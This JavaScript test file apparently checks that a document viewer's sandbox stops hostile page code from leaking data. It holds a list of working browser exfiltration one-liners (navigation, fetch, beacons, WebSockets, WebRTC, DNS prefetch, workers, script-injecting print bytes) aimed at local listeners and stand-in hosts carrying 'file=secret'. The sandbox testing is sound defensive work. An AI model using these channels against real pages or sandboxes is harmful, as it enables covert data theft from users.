// Hostile code in the viewer's page, trying every way out it has: node test/walls.mjs [one way]
// OPEN=1 runs the same code in a page with no walls, to show that what leaves is seen: a way that isn't seen there proves nothing here.
// It runs as a file that had taken the whole page over would, after a real press, and a server, a UDP port and the browser's own
// network log count what leaves. The viewer's code is not trusted to stop anything.
import {createServer} from 'node:http';
import {createSocket} from 'node:dgram';
import {readFileSync, rmSync} from 'node:fs';
import {tmpdir} from 'node:os';
import {chromium} from 'playwright';
import {serve} from './server.mjs';

const got = new Set(), udp = createSocket('udp4'), udp2 = createSocket('udp4'), udp3 = createSocket('udp4'), log = `${tmpdir()}/dview-walls-${process.pid}.json`;
const out = createServer((q, r) => { got.add(q.url.split('/')[1].split('?')[0]); r.setHeader('access-control-allow-origin', '*'); r.end('x'); });
out.on('upgrade', (q, s) => { got.add(q.url.split('/')[1]); s.destroy(); });
await new Promise(k => out.listen(0, '127.0.0.1', k)); await new Promise(k => udp.bind(0, '127.0.0.1', k)); await new Promise(k => udp2.bind(0, '127.0.0.1', k)); udp.on('message', () => got.add('webrtc')); udp2.on('message', () => got.add('webrtc-frame')); await new Promise(k => udp3.bind(0, '127.0.0.1', k)); udp3.on('message', () => got.add('transport'));
const L = `http://127.0.0.1:${out.address().port}/`, U = udp.address().port;
setTimeout(() => { console.log('FAIL ran out of time'); process.exit(2); }, 55000).unref();

const add = "const add=(t,p)=>{const e=document.createElement(t);Object.assign(e,p);document.documentElement.append(e);return e};";
const ways = {
  // the page going somewhere itself
  'go-location': `location.href=L+'go-location?file=secret'`, 'go-replace': `location.replace(L+'go-replace')`, 'go-link': `add('a',{href:L+'go-link'}).click()`,
  'go-refresh': `add('meta',{httpEquiv:'refresh',content:'0;url='+L+'go-refresh'})`, 'go-form': `add('form',{action:L+'go-form',method:'post'}).submit()`,
  'go-top': `top.location=L+'go-top'`, 'go-parent': `add('a',{href:L+'go-parent',target:'_parent'}).click()`,
  'go-data': "location.href='data:text/html,<img src='+L+'go-data>'", 'go-blob': "location.href=URL.createObjectURL(new Blob(['<img src='+L+'go-blob>'],{type:'text/html'}))",
  // new windows, files and frames
  'popup': `open(L+'popup')`, 'popup-link': `add('a',{href:L+'popup-link',target:'_blank'}).click()`, 'download': `add('a',{href:L+'download',download:'x'}).click()`,
  'frame': `add('iframe',{src:L+'frame'})`, 'frame-inside': `const f=add('iframe',{srcdoc:'<p>'});f.onload=()=>{f.onload=null;f.contentWindow.location=L+'frame-inside'}`, 'frame-srcdoc': "add('iframe',{srcdoc:'<img src='+L+'frame-srcdoc>'})", 'object': `add('object',{data:L+'object'})`,
  // asking the network
  'fetch': `fetch(L+'fetch',{mode:'no-cors'})`, 'xhr': `const x=new XMLHttpRequest;x.open('GET',L+'xhr');x.send()`, 'beacon': `navigator.sendBeacon(L+'beacon')`, 'keepalive': `fetch(L+'keepalive',{mode:'no-cors',keepalive:true})`,
  'socket': `new WebSocket(L.replace('http','ws')+'socket')`, 'events': `new EventSource(L+'events')`, 'ping': `add('a',{href:'#x',ping:L+'ping'}).click()`,
  // things a page loads
  'image': `new Image().src=L+'image'`, 'script': `add('script',{src:L+'script'})`, 'style': `add('link',{rel:'stylesheet',href:L+'style'})`, 'css-image': "add('style',{textContent:'html{background:url('+L+'css-image)}'})",
  'font': "add('style',{textContent:'@font-face{font-family:q;src:url('+L+'font)}*{font-family:q!important}'})", 'video': `add('video',{src:L+'video',autoplay:true})`, 'icon': `add('link',{rel:'icon',href:L+'icon'})`, 'manifest': `add('link',{rel:'manifest',href:L+'manifest'})`,
  'import': `import(L+'import').catch(()=>{})`, 'svg-use': `const s=document.createElementNS('http://www.w3.org/2000/svg','svg');s.innerHTML='<image href="'+L+'svg-use"/>';document.body.append(s)`,
  // loading ahead
  'prefetch': `add('link',{rel:'prefetch',href:L+'prefetch'})`, 'preload': `add('link',{rel:'preload',as:'image',href:L+'preload'})`, 'modulepreload': `add('link',{rel:'modulepreload',href:L+'modulepreload'})`,
  'speculation': `add('script',{type:'speculationrules',textContent:JSON.stringify({prefetch:[{source:'list',urls:[L+'speculation']}],prerender:[{source:'list',urls:[L+'speculation']}]})})`,
  'dns': `add('link',{rel:'dns-prefetch',href:'//file-secret.dns-way.example'})`, 'preconnect': `add('link',{rel:'preconnect',href:'http://file-secret.connect-way.example'})`,
  // workers, and what talks past HTTP
  'worker': "new Worker(URL.createObjectURL(new Blob(['fetch(\"'+L+'worker\",{mode:\"no-cors\"})'])))", 'worker-script': "new Worker(URL.createObjectURL(new Blob(['importScripts(\"'+L+'worker-script\")'])))", 'worker-socket': "new Worker(URL.createObjectURL(new Blob(['new WebSocket(\"'+L.replace('http','ws')+'worker-socket\")'])))",
  'service-worker': `navigator.serviceWorker.register(L+'service-worker')`,
  'webrtc': `const c=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:'+U}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))`,
  'webrtc-frame': `const f=add('iframe',{srcdoc:'<p>'});f.onload=()=>{const c=new f.contentWindow.RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:'+U}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))}`,
  'transport': `new WebTransport('https://127.0.0.1:'+U+'/transport')`,
  // the port: an address the host is asked to open
  // the same, from a page the code moved itself to
  'blob-go': "location.href=URL.createObjectURL(new Blob(['<meta http-equiv=refresh content=\"0;url='+L+'blob-go\">'],{type:'text/html'}))",
  'port-link': null, 'port-print': null,
};
const s = await serve(0), base = `http://127.0.0.1:${s.address().port}/`, b = await chromium.launch({args: [`--log-net-log=${log}`]}), tried = [];
const names = Object.keys(ways).filter(n => !process.argv[2] || process.argv[2] === n);
const open_ = process.env.OPEN, port = n => (n === 'webrtc-frame' ? udp2 : n === 'transport' ? udp3 : udp).address().port;
async function bare(name) {
  const c = await b.newContext(), p = await c.newPage(); await p.goto(base + 'test/samples/readme.md'); await p.setContent('<p>open'); await p.mouse.click(60, 100);
  await p.evaluate(`{const L=${JSON.stringify(L)},U=${port(name)};${add}try{${ways[name]}}catch(e){}}0`).catch(() => {}); await p.waitForTimeout(1500); tried.push(name); await c.close();
}
async function one(name) {
  if (open_) return ways[name] && bare(name);
  const c = await b.newContext({viewport: {width: 700, height: 500}}), p = await c.newPage(); let asked = '';
  p.on('dialog', d => { asked = d.message(); d.dismiss().catch(() => {}); });
  await p.goto(base + '#tides.pdf'); const f = () => p.frames().find(f => f !== p.mainFrame() && /viewer/.test(f.url()));
  for (let i = 0; i < 200 && !(await f()?.evaluate(() => !!document.querySelector('.pdf-text')).catch(() => 0)); i++) await p.waitForTimeout(50);
  if (name === 'port-link') {
    // The host asks only after a real press, and shows the whole address, as a link can carry words out by itself.
    // Playwright's own calls count as a press for five seconds, so the first message waits them out.
    const send = ms => p.evaluate(([a, ms]) => { setTimeout(() => port.onmessage({data: {t: 'link', address: a}}), ms); }, [L + 'port-link?file=secret', ms]).then(() => p.waitForTimeout(ms + 300));
    await send(6000); if (asked) got.add('port-link'); await p.mouse.click(60, 400); await send(0); if (!asked.includes(L + 'port-link?file=secret')) got.add('port-link');
    tried.push(name); return c.close();
  }
  await p.mouse.click(60, 400);
  if (name === 'port-print') {
    // Bytes for printing are the page's own making: the host must not run them as a page of its own.
    await p.evaluate(L => { const b = new TextEncoder().encode(`<script>fetch('${L}port-print',{mode:'no-cors'})</script>`).buffer; port.postMessage({t: 'print'}); setTimeout(() => port.onmessage({data: {t: 'printable', type: 'text/html', bytes: b}}), 100); }, L);
    await p.waitForTimeout(1200); tried.push(name); return c.close();
  }
  // By the debugger, which the page's own policy doesn't hold back from starting: what the code then does is held by it.
  await f().evaluate(`{const L=${JSON.stringify(L)},U=${port(name)};${add}try{${ways[name]}}catch(e){}}0`).catch(() => {});
  await p.waitForTimeout(1200); tried.push(name); await c.close();
}
const queue = [...names]; await Promise.all(Array.from({length: 6}, async () => { for (let n; (n = queue.shift());) await one(n).catch(e => { console.log('FAIL', n, 'was not tried:', String(e).slice(0, 160)); }); }));
await b.close(); s.close();
const net = readFileSync(log); rmSync(log, {force: true});
if (net.includes('dns-way.example')) got.add('dns'); if (net.includes('connect-way.example')) got.add('preconnect');
const outs = names.filter(n => got.has(n));
if (open_) { console.log('seen with no walls:', outs.length, 'of', names.length, '\nnot seen, so not proven:', names.filter(n => !got.has(n)).join(', ')); process.exit(0); }
console.log(`${tried.length} of ${names.length} ways tried; ${outs.length ? 'FAIL, these got out: ' + outs.join(', ') : 'ok, nothing got out'}`); process.exit(outs.length || tried.length !== names.length ? 1 : 0);
